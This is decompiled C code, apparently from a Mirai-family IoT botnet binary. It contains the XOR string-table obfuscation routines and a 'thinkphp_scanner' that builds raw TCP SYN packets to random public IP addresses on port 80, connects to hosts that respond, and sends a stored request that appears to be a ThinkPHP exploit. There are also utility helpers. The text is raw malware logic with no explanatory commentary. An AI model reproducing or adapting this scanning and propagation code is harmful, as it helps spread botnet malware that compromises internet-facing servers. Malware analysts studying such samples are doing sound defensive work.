  *(undefined4 *)(iVar2 + 0x90) = uVar1;
  uVar1 = malloc(8);
  iVar3 = DAT_0001a780 + 0x1a598;
  util_memcpy(uVar1,iVar3,8);
  *(undefined4 *)(iVar2 + 0x98) = uVar1;
  *(undefined2 *)(iVar2 + 0x9c) = 8;
  uVar1 = malloc(0x15);
  util_memcpy(uVar1,iVar4,0x15);
  *(undefined4 *)(iVar2 + 0xa0) = uVar1;
  *(undefined2 *)(iVar2 + 0xa4) = 0x15;
  uVar1 = malloc(0x15);
  util_memcpy(uVar1,iVar4,0x15);
  *(undefined4 *)(iVar2 + 0xa8) = uVar1;
  *(undefined2 *)(iVar2 + 0xac) = 0x15;
  uVar1 = malloc(0x11);
  util_memcpy(uVar1,DAT_0001a784 + 0x1a608,0x11);
  *(undefined4 *)(iVar2 + 0xb0) = uVar1;
  *(undefined2 *)(iVar2 + 0xb4) = 0x11;
  uVar1 = malloc(0xc);
  util_memcpy(uVar1,DAT_0001a788 + 0x1a628,0xc);
  *(undefined4 *)(iVar2 + 0xb8) = uVar1;
  *(undefined2 *)(iVar2 + 0xbc) = 0xc;
  uVar1 = malloc(0xe);
  util_memcpy(uVar1,DAT_0001a78c + 0x1a650,0xe);
  *(undefined4 *)(iVar2 + 0xc0) = uVar1;
  *(undefined2 *)(iVar2 + 0xc4) = 0xe;
  uVar1 = malloc(0x13);
  util_memcpy(uVar1,DAT_0001a790 + 0x1a678,0x13);
  *(undefined4 *)(iVar2 + 200) = uVar1;
  *(undefined2 *)(iVar2 + 0xcc) = 0x13;
  uVar1 = malloc(8);
  util_memcpy(uVar1,iVar3,8);
  *(undefined4 *)(iVar2 + 0xd0) = uVar1;
  *(undefined2 *)(iVar2 + 0xd4) = 8;
  uVar1 = malloc(5);
  util_memcpy(uVar1,DAT_0001a794 + 0x1a6c0,5);
  *(undefined4 *)(iVar2 + 0xd8) = uVar1;
  *(undefined2 *)(iVar2 + 0xdc) = 5;
  uVar1 = malloc(6);
  util_memcpy(uVar1,DAT_0001a798 + 0x1a6ec,6);
  *(undefined4 *)(iVar2 + 0xe0) = uVar1;
  *(undefined2 *)(iVar2 + 0xe4) = 6;
  uVar1 = malloc(0x17);
  util_memcpy(uVar1,DAT_0001a79c + 0x1a70c,0x17);
  *(undefined4 *)(iVar2 + 0xe8) = uVar1;
  *(undefined2 *)(iVar2 + 0xec) = 0x17;
  return;
}

// ---- table_unlock_val @ 0001a7a0 ----

void table_unlock_val(int param_1)

{
  int iVar1;
  int iVar2;
  int iVar3;
  int iVar4;
  undefined4 uVar5;
  
  uVar5 = *(undefined4 *)(DAT_0001a240 + 0x1a1b0);
  iVar1 = *(int *)(DAT_0001a244 + 0x1a1bc + DAT_0001a248);
  iVar3 = iVar1 + param_1 * 8;
  if (*(short *)(iVar3 + 4) != 0) {
    iVar2 = 0;
    do {
      iVar4 = *(int *)(iVar1 + param_1 * 8);
      *(byte *)(iVar4 + iVar2) = *(byte *)(iVar4 + iVar2) ^ (byte)uVar5;
      iVar4 = *(int *)(iVar1 + param_1 * 8);
      *(byte *)(iVar4 + iVar2) = *(byte *)(iVar4 + iVar2) ^ (byte)((uint)uVar5 >> 8);
      iVar4 = *(int *)(iVar1 + param_1 * 8);
      *(byte *)(iVar4 + iVar2) = *(byte *)(iVar4 + iVar2) ^ (byte)((uint)uVar5 >> 0x10);
      iVar4 = *(int *)(iVar1 + param_1 * 8);
      *(byte *)(iVar4 + iVar2) = *(byte *)(iVar4 + iVar2) ^ (byte)((uint)uVar5 >> 0x18);
      iVar2 = iVar2 + 1;
    } while (iVar2 < (int)(uint)*(ushort *)(iVar3 + 4));
  }
  return;
}

// ---- table_lock_val @ 0001a7a4 ----

void table_lock_val(int param_1)

{
  int iVar1;
  int iVar2;
  int iVar3;
  int iVar4;
  undefined4 uVar5;
  
  uVar5 = *(undefined4 *)(DAT_0001a240 + 0x1a1b0);
  iVar1 = *(int *)(DAT_0001a244 + 0x1a1bc + DAT_0001a248);
  iVar3 = iVar1 + param_1 * 8;
  if (*(short *)(iVar3 + 4) != 0) {
    iVar2 = 0;
    do {
      iVar4 = *(int *)(iVar1 + param_1 * 8);
      *(byte *)(iVar4 + iVar2) = *(byte *)(iVar4 + iVar2) ^ (byte)uVar5;
      iVar4 = *(int *)(iVar1 + param_1 * 8);
      *(byte *)(iVar4 + iVar2) = *(byte *)(iVar4 + iVar2) ^ (byte)((uint)uVar5 >> 8);
      iVar4 = *(int *)(iVar1 + param_1 * 8);
      *(byte *)(iVar4 + iVar2) = *(byte *)(iVar4 + iVar2) ^ (byte)((uint)uVar5 >> 0x10);
      iVar4 = *(int *)(iVar1 + param_1 * 8);
      *(byte *)(iVar4 + iVar2) = *(byte *)(iVar4 + iVar2) ^ (byte)((uint)uVar5 >> 0x18);
      iVar2 = iVar2 + 1;
    } while (iVar2 < (int)(uint)*(ushort *)(iVar3 + 4));
  }
  return;
}

// ---- table_retrieve_val @ 0001a7a8 ----

undefined4 table_retrieve_val(int param_1,uint *param_2)

{
  undefined4 uVar1;
  uint uVar2;
  int iVar3;
  
  iVar3 = *(int *)(DAT_0001a7d0 + 0x1a7b8 + DAT_0001a7d4);
  uVar2 = DAT_0001a7d4;
  if (param_2 != (uint *)0x0) {
    uVar2 = (uint)*(ushort *)(iVar3 + param_1 * 8 + 4);
  }
  uVar1 = *(undefined4 *)(iVar3 + param_1 * 8);
  if (param_2 != (uint *)0x0) {
    *param_2 = uVar2;
  }
  return uVar1;
}

// ---- thinkphp_setup_connection @ 0001a7d8 ----

void thinkphp_setup_connection(int *param_1)

{
  int iVar1;
  uint uVar2;
  sockaddr local_28;
  
  local_28.sa_family = 0;
  local_28.sa_data[0] = '\0';
  local_28.sa_data[1] = '\0';
  local_28.sa_data[2] = '\0';
  local_28.sa_data[3] = '\0';
  local_28.sa_data[4] = '\0';
  local_28.sa_data[5] = '\0';
  local_28.sa_data[6] = '\0';
  local_28.sa_data[7] = '\0';
  local_28.sa_data[8] = '\0';
  local_28.sa_data[9] = '\0';
  local_28.sa_data[10] = '\0';
  local_28.sa_data[0xb] = '\0';
  local_28.sa_data[0xc] = '\0';
  local_28.sa_data[0xd] = '\0';
  if (*param_1 != -1) {
    close(*param_1);
  }
  iVar1 = socket(2,1,0);
  *param_1 = iVar1;
  if (iVar1 != -1) {
    param_1[5] = 0;
    util_zero(param_1 + 6,0x100);
    iVar1 = *param_1;
    uVar2 = fcntl(iVar1,3,0);
    fcntl(iVar1,4,uVar2 | 0x800);
    uVar2 = (uint)*(ushort *)(param_1 + 4);
    if (1 < param_1[2] - 2U) {
      uVar2 = 1;
    }
    local_28.sa_data._2_4_ = param_1[3];
    param_1[1] = *(int *)(DAT_0001a8b8 + 0x1a888);
    local_28.sa_data._0_2_ = *(ushort *)(param_1 + 4);
    local_28.sa_family = 2;
    if (1 < param_1[2] - 2U) {
      param_1[2] = uVar2;
    }
    connect(*param_1,&local_28,0x10);
  }
  return;
}

// ---- thinkphp_scanner @ 0001a8bc ----
void thinkphp_scanner(void)

{
  uint16_t __netshort;
  uint16_t uVar1;
  undefined2 uVar2;
  uint16_t uVar3;
  __pid_t _Var4;
  int iVar5;
  undefined4 uVar6;
  undefined4 *puVar7;
  uint uVar8;
  int *piVar9;
  ssize_t sVar10;
  uint32_t uVar11;
  uint uVar12;
  uint uVar13;
  int iVar14;
  size_t sVar15;
  undefined4 *puVar16;
  int iVar17;
  char *pcVar18;
  int *piVar19;
  uint uVar20;
  int *piVar21;
  char *pcVar22;
  void *pvVar23;
  int iVar24;
  int *piVar25;
  int iVar26;
  int *piVar27;
  uint uVar28;
  int *piVar29;
  int local_6d8;
  uint32_t local_6bc;
  int local_6b4;
  int local_6b0 [7];
  uint auStack_694 [32];
  sockaddr local_614;
  int local_604;
  uint16_t local_600;
  uint16_t local_5fe;
  uint32_t local_5f8;
  byte local_5f3;
  
  local_6b4 = 0;
  _Var4 = fork();
  iVar24 = DAT_0001b358 + 0x1a900;
  *(__pid_t *)(DAT_0001b354 + 0x1a8f8) = _Var4;
  if (0 < _Var4 || _Var4 == -1) {
    return;
  }
  iVar5 = util_local_addr();
  piVar21 = *(int **)(iVar24 + DAT_0001b35c);
  *piVar21 = iVar5;
  rand_init();
  uVar6 = __time64(0);
  *(undefined4 *)(DAT_0001b360 + 0x1a940) = uVar6;
  puVar7 = (undefined4 *)calloc(0x80,DAT_0001b364);
  piVar19 = *(int **)(iVar24 + DAT_0001b368);
  *piVar19 = (int)puVar7;
  puVar16 = puVar7 + 0xa300;
  do {
    puVar7[2] = 0;
    *puVar7 = 0xffffffff;
    puVar7 = puVar7 + 0x146;
  } while (puVar16 != puVar7);
  local_6b4 = 0x80;
  iVar24 = socket(2,3,6);
  piVar25 = (int *)(DAT_0001b36c + 0x1a9a8);
  *piVar25 = iVar24;
  if (iVar24 != -1) {
    uVar8 = fcntl(iVar24,3,0);
    fcntl(iVar24,4,uVar8 | 0x800);
    local_6b4 = 1;
    iVar24 = setsockopt(*piVar25,0,3,&local_6b4,4);
    uVar8 = DAT_0001b370;
    if (iVar24 == 0) {
      do {
        __netshort = rand_next();
        uVar1 = ntohs(__netshort);
        iVar24 = DAT_0001b374;
      } while (uVar1 <= uVar8);
      *(undefined1 *)(DAT_0001b374 + 0x1aa34) = 0x45;
      uVar1 = htons(0x28);
      *(uint16_t *)(iVar24 + 0x1aa36) = uVar1;
      uVar2 = rand_next();
      *(undefined2 *)(iVar24 + 0x1aa38) = uVar2;
      *(undefined2 *)(iVar24 + 0x1aa3c) = 0x640;
      uVar1 = htons(0x50);
      *(byte *)(iVar24 + 0x1aa54) = *(byte *)(iVar24 + 0x1aa54) & 0x5f | 0x50;
      *(uint16_t *)(iVar24 + 0x1aa48) = __netshort;
      *(uint16_t *)(iVar24 + 0x1aa4a) = uVar1;
      uVar2 = rand_next();
      *(byte *)(iVar24 + 0x1aa55) = *(byte *)(iVar24 + 0x1aa55) | 2;
      piVar25 = (int *)(DAT_0001b378 + 0x1aa98);
      *(undefined2 *)(iVar24 + 0x1aa56) = uVar2;
LAB_0001aabc:
      do {
        iVar24 = DAT_0001b394;
        iVar5 = *(int *)(DAT_0001b37c + 0x1aac8);
        if (iVar5 != local_6d8) {
          local_6b4 = 0;
          do {
            local_614.sa_family = 0;
            local_614.sa_data[0] = '\0';
            local_614.sa_data[1] = '\0';
            local_614.sa_data[2] = '\0';
            local_614.sa_data[3] = '\0';
            local_614.sa_data[4] = '\0';
            local_614.sa_data[5] = '\0';
            local_614.sa_data[6] = '\0';
            local_614.sa_data[7] = '\0';
            local_614.sa_data[8] = '\0';
            local_614.sa_data[9] = '\0';
            local_614.sa_data[10] = '\0';
            local_614.sa_data[0xb] = '\0';
            local_614.sa_data[0xc] = '\0';
            local_614.sa_data[0xd] = '\0';
            uVar2 = rand_next();
            iVar17 = *piVar21;
            *(undefined2 *)(iVar24 + 0x1ae30) = uVar2;
            *(int *)(iVar24 + 0x1ae38) = iVar17;
            uVar28 = DAT_0001b39c;
            uVar8 = DAT_0001b398;
LAB_0001ae50:
            do {
              do {
                while( true ) {
                  do {
                    uVar12 = rand_next();
                    uVar13 = __time64(0);
                    srand(uVar13);
                    uVar13 = uVar12 & 0xff;
                  } while (uVar13 == 0 || uVar13 == 0x7f);
                  if (uVar13 < 0x11) break;
                  if ((uVar13 != 0x38) &&
                     (uVar20 = uVar12 >> 8 & 0xff, uVar13 != 0xc0 || uVar20 != 0xa8)) {
                    if (uVar20 < 0x10 || uVar13 != 0xac) goto LAB_0001ae8c;
                    if (0x1f < uVar20) {
LAB_0001afe8:
                      if (1 < (uVar13 + 0x2a & 0xff)) goto LAB_0001aeb0;
                    }
                  }
                }
              } while ((2 < uVar13) && ((uVar28 >> uVar13 & 1) != 0));
              uVar20 = uVar12 >> 8 & 0xff;
LAB_0001ae8c:
              if (uVar20 < 0x40 || uVar13 != 100) {
                if (uVar13 != 0xa9 || uVar20 != 0xff) {
                  if (uVar20 < 0x12 || uVar13 != 0xc6) {
                    if (uVar13 < 0xe0) {
                      if (0x37 < uVar13) goto LAB_0001afe8;
                      if (uVar13 < 0x1a) {
                        if (0x10 < uVar13 - 6) break;
                        uVar13 = uVar8 >> uVar13;
                      }
                      else {
                        uVar13 = DAT_0001b3ac >> (uVar13 - 0x1a & 0xff);
                      }
                      if ((uVar13 & 1) == 0) break;
                    }
                  }
                  else if (0x13 < uVar20) break;
                }
                goto LAB_0001ae50;
              }
            } while (uVar20 < 0x7f);
LAB_0001aeb0:
            uVar28 = uVar12 >> 8;
            iVar17 = rand();
            iVar17 = iVar17 + ((int)((ulonglong)((longlong)iVar17 * (longlong)DAT_0001b3a0) >> 0x20)
                              - (iVar17 >> 0x1f)) * -3;
            uVar8 = uVar12 >> 0x10;
            uVar12 = uVar12 >> 0x18;
            if (iVar17 == 0) {
              local_6bc = htonl((uVar28 & 0xff) << 0x10 | DAT_0001b3b0 & uVar8 << 8 | 0x58000000 |
                                uVar12);
            }
            else if (iVar17 == 1) {
              local_6bc = htonl((uVar28 & 0xff) << 0x10 | DAT_0001b3b0 & uVar8 << 8 | 0x5f000000 |
                                uVar12);
            }
            else if (iVar17 == 2) {
              local_6bc = htonl((uVar28 & 0xff) << 0x10 | DAT_0001b3b0 & uVar8 << 8 | 0x70000000 |
                                uVar12);
            }
            iVar17 = DAT_0001b3a4;
            pvVar23 = (void *)(DAT_0001b3a4 + 0x1aefc);
            *(uint32_t *)(DAT_0001b3a4 + 0x1af0c) = local_6bc;
            *(undefined2 *)(iVar17 + 0x1af06) = 0;
            uVar2 = checksum_generic(pvVar23,0x14);
            *(undefined2 *)(iVar17 + 0x1af06) = uVar2;
            uVar1 = htons(0x50);
            *(uint16_t *)(iVar17 + 0x1af12) = uVar1;
            *(undefined4 *)(iVar17 + 0x1af14) = *(undefined4 *)(iVar17 + 0x1af0c);
            *(undefined2 *)(iVar17 + 0x1af20) = 0;
            uVar1 = htons(0x14);
            uVar2 = checksum_tcpudp(pvVar23,iVar17 + 0x1af10,uVar1);
            *(undefined2 *)(iVar17 + 0x1af20) = uVar2;
            local_614.sa_family = 2;
            local_614.sa_data._2_4_ = *(undefined4 *)(iVar17 + 0x1af0c);
            sendto(*(int *)(DAT_0001b3a8 + 0x1af68),pvVar23,0x28,0x4000,&local_614,0x10);
            local_6b4 = local_6b4 + 1;
            local_6d8 = iVar5;
          } while (local_6b4 < 0xa0);
        }
        piVar9 = __errno_location();
        sVar15 = DAT_0001b384;
        iVar24 = 0;
        piVar27 = (int *)(DAT_0001b380 + 0x1aaf0);
        while( true ) {
          do {
            do {
              *piVar9 = 0;
              sVar10 = recvfrom(*piVar27,&local_614,sVar15,0x4000,(sockaddr *)0x0,(socklen_t *)0x0);
              uVar1 = local_600;
              if ((sVar10 < 1) || (*piVar9 == 0xb)) goto LAB_0001abf8;
            } while (((sVar10 < 0x28) ||
                     ((((local_604 != *piVar21 || (local_614.sa_data[7] != '\x06')) ||
                       (uVar3 = htons(0x50), uVar1 != uVar3)) ||
                      ((local_5fe != __netshort || ((local_5f3 & 0x12) != 0x12)))))) ||
                    ((local_5f3 & 5) != 0));
            uVar11 = ntohl(local_5f8);
            uVar11 = htonl(uVar11 - 1);
          } while (uVar11 != local_614.sa_data._10_4_);
          if (0x7f < iVar24) break;
          iVar5 = *piVar19 + iVar24 * 0x518;
          while (*(int *)(iVar5 + 8) != 0) {
            iVar24 = iVar24 + 1;
            iVar5 = iVar5 + 0x518;
            if (iVar24 == 0x80) goto LAB_0001abf8;
          }
          *(undefined4 *)(iVar5 + 0xc) = local_614.sa_data._10_4_;
          *(uint16_t *)(iVar5 + 0x10) = local_600;
          thinkphp_setup_connection();
        }
LAB_0001abf8:
        iVar24 = DAT_0001b388;
        uVar28 = 0;
        memset(auStack_694,0,0x80);
        memset(&local_614,0,0x80);
        uVar8 = 0;
        local_6b4 = 0;
        do {
          while( true ) {
            iVar5 = local_6b4;
            iVar17 = *piVar19;
            iVar26 = iVar17 + local_6b4 * 0x518;
            if (*(int *)(iVar26 + 8) != 0) break;
LAB_0001ac64:
            local_6b4 = local_6b4 + 1;
            if (0x7f < local_6b4) goto LAB_0001acf4;
          }
          uVar12 = *(uint *)(iVar17 + local_6b4 * 0x518);
          if (5 < (uint)(*(int *)(iVar24 + 0x1ac40) - *(int *)(iVar26 + 4))) {
            close(uVar12);
            *(undefined4 *)(iVar17 + iVar5 * 0x518) = 0xffffffff;
            *(undefined4 *)(iVar26 + 8) = 0;
            util_zero(iVar26 + 0x18,0x100);
            goto LAB_0001ac64;
          }
          uVar20 = 1 << (uVar12 & 0x1f);
          uVar13 = uVar12 >> 5;
          if (2 < *(int *)(iVar26 + 8) - 1U) {
            if ((int)uVar8 < (int)uVar12) {
              uVar8 = uVar12;
            }
            auStack_694[uVar13] = auStack_694[uVar13] | uVar20;
            goto LAB_0001ac64;
          }
          if ((int)uVar28 < (int)uVar12) {
            uVar28 = uVar12;
          }
          local_6b4 = local_6b4 + 1;
          *(uint *)(local_614.sa_data + uVar13 * 4 + -2) =
               *(uint *)(local_614.sa_data + uVar13 * 4 + -2) | uVar20;
        } while (local_6b4 < 0x80);
LAB_0001acf4:
        if ((int)uVar8 < (int)uVar28) {
          uVar8 = uVar28;
        }
        local_6b0[4] = 0;
        local_6b0[5] = 0;
        iVar24 = DAT_0001b38c + 0x1ad2c;
        local_6b0[2] = 1;
        local_6b0[3] = 0;
        __select_time64(uVar8 + 1,auStack_694,&local_614,0,local_6b0 + 2);
        uVar6 = __time64(0);
        *(undefined4 *)(DAT_0001b390 + 0x1ad64) = uVar6;
        local_6b4 = 0;
        do {
          while( true ) {
            iVar5 = local_6b4;
            iVar17 = *piVar19;
            uVar8 = *(uint *)(iVar17 + local_6b4 * 0x518);
            piVar27 = (int *)(iVar17 + local_6b4 * 0x518);
            if (uVar8 != 0xffffffff) break;
LAB_0001adc0:
            local_6b4 = local_6b4 + 1;
            if (0x7f < local_6b4) goto LAB_0001aabc;
          }
          if ((*(uint *)(local_614.sa_data + (uVar8 >> 5) * 4 + -2) >> (uVar8 & 0x1f) & 1) != 0) {
            iVar26 = 0;
            local_6b0[1] = 4;
            local_6b0[0] = 0;
            iVar14 = getsockopt(uVar8,1,4,local_6b0,(socklen_t *)(local_6b0 + 1));
            if (iVar14 == 0 && local_6b0[0] == 0) {
              if (piVar27[2] == 2) {
                piVar29 = piVar27 + 0x46;
                util_strcpy(piVar29,iVar24);
                iVar26 = *(int *)(iVar17 + iVar5 * 0x518);
                sVar15 = util_strlen(piVar29);
                send(iVar26,piVar29,sVar15,0x4000);
                util_zero(piVar29,0x400);
                util_zero(piVar27 + 6,0x100);
                close(*(int *)(iVar17 + iVar5 * 0x518));
                thinkphp_setup_connection(piVar27);
                iVar26 = 3;
              }
              else {
                uVar8 = *(uint *)(iVar17 + iVar5 * 0x518);
                if (piVar27[2] != 3) {
                  piVar27[2] = 2;
                  if ((auStack_694[uVar8 >> 5] >> (uVar8 & 0x1f) & 1) != 0) goto LAB_0001b09c;
                  goto LAB_0001b134;
                }
                close(uVar8);
                *(undefined4 *)(iVar17 + iVar5 * 0x518) = 0xffffffff;
                iVar26 = 0;
              }
            }
            else {
              close(*(int *)(iVar17 + iVar5 * 0x518));
              *(undefined4 *)(iVar17 + iVar5 * 0x518) = 0xffffffff;
            }
            piVar27[2] = iVar26;
            goto LAB_0001adc0;
          }
          if (((auStack_694[uVar8 >> 5] >> (uVar8 & 0x1f) & 1) == 0) || (piVar27[2] == 0))
          goto LAB_0001adc0;
LAB_0001b09c:
          piVar29 = piVar27 + 6;
          do {
            if (piVar27[5] == 0x100) {
              memmove(piVar29,piVar27 + 0x16,0xc0);
              piVar27[5] = 0xc0;
            }
            *piVar9 = 0;
            pvVar23 = (void *)((int)piVar29 + piVar27[5]);
            sVar10 = recv(*piVar27,pvVar23,0x100 - piVar27[5],0x4000);
            if (sVar10 < 1) {
              if (sVar10 == 0) {
                *piVar9 = 0x68;
              }
              else {
                if (sVar10 != -1) goto LAB_0001b0fc;
                if (*piVar9 == 0xb) break;
              }
              if (piVar27[2] != 2) {
                close(*piVar27);
                *(undefined4 *)(iVar17 + iVar5 * 0x518) = 0xffffffff;
                piVar27[2] = 0;
                util_zero(piVar29,0x100);
                break;
              }
              close(*piVar27);
              thinkphp_setup_connection(piVar27);
            }
            else {
              pcVar22 = (char *)((int)pvVar23 + -1);
              pcVar18 = pcVar22 + sVar10;
              do {
                pcVar22 = pcVar22 + 1;
                if (*pcVar22 == '\0') {
                  *pcVar22 = 'A';
                }
              } while (pcVar22 != pcVar18);
LAB_0001b0fc:
              piVar27[5] = piVar27[5] + sVar10;
              piVar27[1] = *piVar25;
              iVar26 = util_strlen(piVar29);
              *(undefined1 *)((int)piVar27 + iVar26 + 0x18) = 0;
            }
          } while (piVar27[2] != 0);
LAB_0001b134:
          local_6b4 = local_6b4 + 1;
        } while (local_6b4 < 0x80);
      } while( true );
    }
    close(*piVar25);
  }
  exit(0);
}

// ---- util_strlen @ 0001b3b4 ----

int util_strlen(char *param_1)

{
  char cVar1;
  int iVar2;
  char *pcVar3;
  
  if (*param_1 == '\0') {
    return 0;
  }
  iVar2 = 0;
  pcVar3 = param_1 + 1;
  do {
    cVar1 = *pcVar3;
    iVar2 = iVar2 + 1;
    pcVar3 = pcVar3 + 1;
  } while (cVar1 != '\0');
  return iVar2;
}

// ---- util_strcmp @ 0001b3dc ----

undefined1 util_strcmp(char *param_1,char *param_2)

{
  char cVar1;
  char cVar2;
  char *pcVar3;
  int iVar4;
  int iVar5;
  
  if (*param_1 == '\0') {
    iVar4 = 0;
    if (*param_2 == '\0') {
      iVar4 = 0;
      goto LAB_0001b434;
    }
  }
  else {
    iVar4 = 0;
    pcVar3 = param_1 + 1;
    do {
      cVar1 = *pcVar3;
      iVar4 = iVar4 + 1;
      pcVar3 = pcVar3 + 1;
    } while (cVar1 != '\0');
    if (*param_2 == '\0') {
      return 0;
    }
  }
  iVar5 = 0;
  pcVar3 = param_2 + 1;
  do {
    cVar1 = *pcVar3;
    iVar5 = iVar5 + 1;
    pcVar3 = pcVar3 + 1;
  } while (cVar1 != '\0');
  if (iVar5 != iVar4) {
    return 0;
  }
LAB_0001b434:
  pcVar3 = param_1;
  do {
    if (pcVar3 == param_1 + iVar4) {
      return 1;
    }
    cVar1 = *pcVar3;
    cVar2 = *param_2;
    param_2 = param_2 + 1;
    pcVar3 = pcVar3 + 1;
  } while (cVar1 == cVar2);
  return 0;
}

// ---- util_strcpy @ 0001b47c ----

void util_strcpy(undefined4 *param_1,char *param_2)

{
  char cVar1;
  uint uVar2;
  undefined4 *puVar3;
  undefined4 *puVar4;
  uint uVar5;
  char *pcVar6;
  uint uVar7;
  char *pcVar8;
  
  pcVar6 = param_2 + 1;
  if (*param_2 == '\0') {
    uVar2 = 0;
  }
  else {
    uVar2 = 0;
    pcVar8 = pcVar6;
    do {
      uVar7 = uVar2;
      cVar1 = *pcVar8;
      uVar2 = uVar7 + 1;
      pcVar8 = pcVar8 + 1;
    } while (cVar1 != '\0');
    if (6 < uVar2 &&
        ((((uint)param_2 | (uint)param_1) & 3) == 0 && 2 < (uint)((int)param_1 - (int)pcVar6))) {
      uVar7 = uVar7 + 2;
      pcVar6 = param_2 + -4;
      puVar3 = param_1;
      do {
        pcVar6 = pcVar6 + 4;
        puVar4 = puVar3 + 1;
        *puVar3 = *(undefined4 *)pcVar6;
        puVar3 = puVar4;
      } while (puVar4 != (undefined4 *)((int)param_1 + (uVar7 & 0xfffffffc)));
      uVar5 = uVar7 & 0xfffffffc;
      if (((uVar7 != uVar5) && (*(char *)((int)param_1 + uVar5) = param_2[uVar5], uVar2 != uVar5))
         && (*(char *)((int)param_1 + uVar5 + 1) = param_2[uVar5 + 1], uVar2 - uVar5 != 1)) {
        *(char *)((int)param_1 + uVar5 + 2) = param_2[uVar5 + 2];
      }
      return;
    }
  }
  pcVar8 = (char *)((int)param_1 - 1);
  while( true ) {
    pcVar8 = pcVar8 + 1;
    *pcVar8 = pcVar6[-1];
    if (pcVar6 == param_2 + uVar2 + 1) break;
    pcVar6 = pcVar6 + 1;
  }
  return;
}

// ---- util_memcpy @ 0001b580 ----

void util_memcpy(undefined4 *param_1,uint param_2,uint param_3)

{
  undefined1 *puVar1;
  int iVar2;
  undefined4 *puVar3;
  undefined4 *puVar4;
  uint uVar5;
  uint uVar6;
  undefined4 *puVar7;
  bool bVar8;
  bool bVar9;
  
  if (param_3 == 0) {
    return;
  }
  iVar2 = param_2 + 1;
  uVar6 = (int)param_1 - iVar2;
  uVar5 = param_3 - 1;
  bVar9 = 1 < uVar6;
  bVar8 = uVar6 == 2;
  if (2 < uVar6) {
    bVar9 = 5 < uVar5;
    bVar8 = uVar5 == 6;
  }
  if ((((uint)param_1 | param_2) & 3) != 0 || (!bVar9 || bVar8)) {
    puVar1 = (undefined1 *)((int)param_1 - 1);
    while( true ) {
      puVar1 = puVar1 + 1;
      *puVar1 = *(undefined1 *)(iVar2 + -1);
      if (iVar2 == param_2 + param_3) break;
      iVar2 = iVar2 + 1;
    }
    return;
  }
  puVar7 = (undefined4 *)(param_2 - 4);
  puVar3 = param_1;
  do {
    puVar7 = puVar7 + 1;
    puVar4 = puVar3 + 1;
    *puVar3 = *puVar7;
    puVar3 = puVar4;
  } while (puVar4 != (undefined4 *)((int)param_1 + (param_3 & 0xfffffffc)));
  uVar6 = param_3 & 0xfffffffc;
  if (((param_3 != uVar6) &&
      (*(undefined1 *)((int)param_1 + uVar6) = *(undefined1 *)(param_2 + uVar6), uVar5 != uVar6)) &&
     (*(undefined1 *)((int)param_1 + uVar6 + 1) = *(undefined1 *)(param_2 + uVar6 + 1),
     uVar5 - uVar6 != 1)) {
    *(undefined1 *)((int)param_1 + uVar6 + 2) = *(undefined1 *)(param_2 + uVar6 + 2);
  }
  return;
}

// ---- util_zero @ 0001b64c ----

void util_zero(void *param_1,size_t param_2)

{
  if (param_2 == 0) {
    return;
  }
  memset(param_1,0,param_2);
  return;
}

// ---- util_atoi @ 0001b668 ----

uint util_atoi(byte *param_1,int param_2)

{
  bool bVar1;
  int iVar2;
  int iVar3;
  uint uVar4;
  byte *pbVar5;
  uint uVar6;
  uint uVar7;
  undefined8 uVar8;
  
  do {
    while( true ) {
      pbVar5 = param_1;
      param_1 = pbVar5 + 1;
      uVar4 = (uint)*pbVar5;
      if (10 < uVar4) break;
      if (uVar4 < 9) {
        uVar6 = 0x7fffffff;
        bVar1 = false;
        goto LAB_0001b698;
      }
    }
  } while (uVar4 == 0x20);
  if (uVar4 == 0x2d) {
    uVar6 = 0x80000000;
    bVar1 = true;
    uVar4 = (uint)pbVar5[1];
    param_1 = pbVar5 + 2;
  }
  else {
    uVar6 = 0x7fffffff;
    bVar1 = false;
    if (uVar4 == 0x2b) {
      uVar4 = (uint)pbVar5[1];
      param_1 = pbVar5 + 2;
    }
  }
LAB_0001b698:
  uVar8 = __aeabi_uidivmod(uVar6,param_2);
  iVar2 = 0;
  uVar7 = 0;
  do {
    if (uVar4 - 0x30 < 10) {
      iVar3 = uVar4 - 0x30;
    }
    else {
      if (0x19 < (uVar4 & 0xdf) - 0x41) {
LAB_0001b75c:
        if ((iVar2 != -1) && (uVar6 = uVar7, bVar1)) {
          uVar6 = -uVar7;
        }
        return uVar6;
      }
      if ((uVar4 - 0x41 & 0xff) < 0x1a) {
        iVar3 = 0x37;
      }
      else {
        iVar3 = 0x57;
      }
      iVar3 = uVar4 - iVar3;
    }
    if (param_2 <= iVar3) goto LAB_0001b75c;
    if (((uint)uVar8 < uVar7 || iVar2 < 0) ||
       ((int)((ulonglong)uVar8 >> 0x20) < iVar3 && uVar7 == (uint)uVar8)) {
      iVar2 = -1;
    }
    else {
      iVar2 = 1;
      uVar7 = param_2 * uVar7 + iVar3;
    }
    uVar4 = (uint)*param_1;
    param_1 = param_1 + 1;
  } while( true );
}

// ---- util_itoa @ 0001b798 ----

undefined1 * util_itoa(uint param_1,uint param_2,undefined1 *param_3)

{
  bool bVar1;
  char *__src;
  char *pcVar2;
  uint unaff_r4;
  uint uVar3;
  int iVar4;
  undefined1 *puVar5;
  int iVar6;
  bool bVar7;
  longlong lVar8;
  char acStack_45 [33];
  undefined1 local_24 [8];
  
  if (param_3 == (undefined1 *)0x0) {
    return (undefined1 *)0x0;
  }
  if (param_1 == 0) {
    param_3[1] = 0;
    *param_3 = 0x30;
    return param_3;
  }
  uVar3 = param_1 >> 0x1f;
  if (param_2 != 10) {
    uVar3 = 0;
  }
  bVar7 = uVar3 != 0;
  if (!bVar7) {
    unaff_r4 = param_1;
  }
  local_24[1] = 0;
  if (bVar7) {
    unaff_r4 = -param_1;
  }
  puVar5 = local_24 + 1;
  iVar4 = 0x20;
  do {
    iVar6 = iVar4;
    lVar8 = __aeabi_uidivmod(unaff_r4,param_2);
    iVar4 = (int)((ulonglong)lVar8 >> 0x20);
    if (lVar8 < 0xa00000000) {
      uVar3 = iVar4 + 0x30;
    }
    else {
      uVar3 = iVar4 + 0x37;
    }
    puVar5 = puVar5 + -1;
    *puVar5 = (char)uVar3;
    bVar1 = param_2 <= unaff_r4;
    unaff_r4 = (uint)lVar8;
    iVar4 = iVar6 + -1;
  } while (bVar1);
  if (bVar7) {
    __src = acStack_45 + iVar6;
    acStack_45[iVar6] = '-';
  }
  else {
    __src = acStack_45 + iVar6 + 1;
    if ((uVar3 & 0xff) == 0) {
      iVar4 = 0;
      goto LAB_0001b854;
    }
  }
  iVar4 = 0;
  pcVar2 = __src;
  do {
    pcVar2 = pcVar2 + 1;
    iVar4 = iVar4 + 1;
  } while (*pcVar2 != '\0');
LAB_0001b854:
  memcpy(param_3,__src,iVar4 + 1);
  return param_3;
}

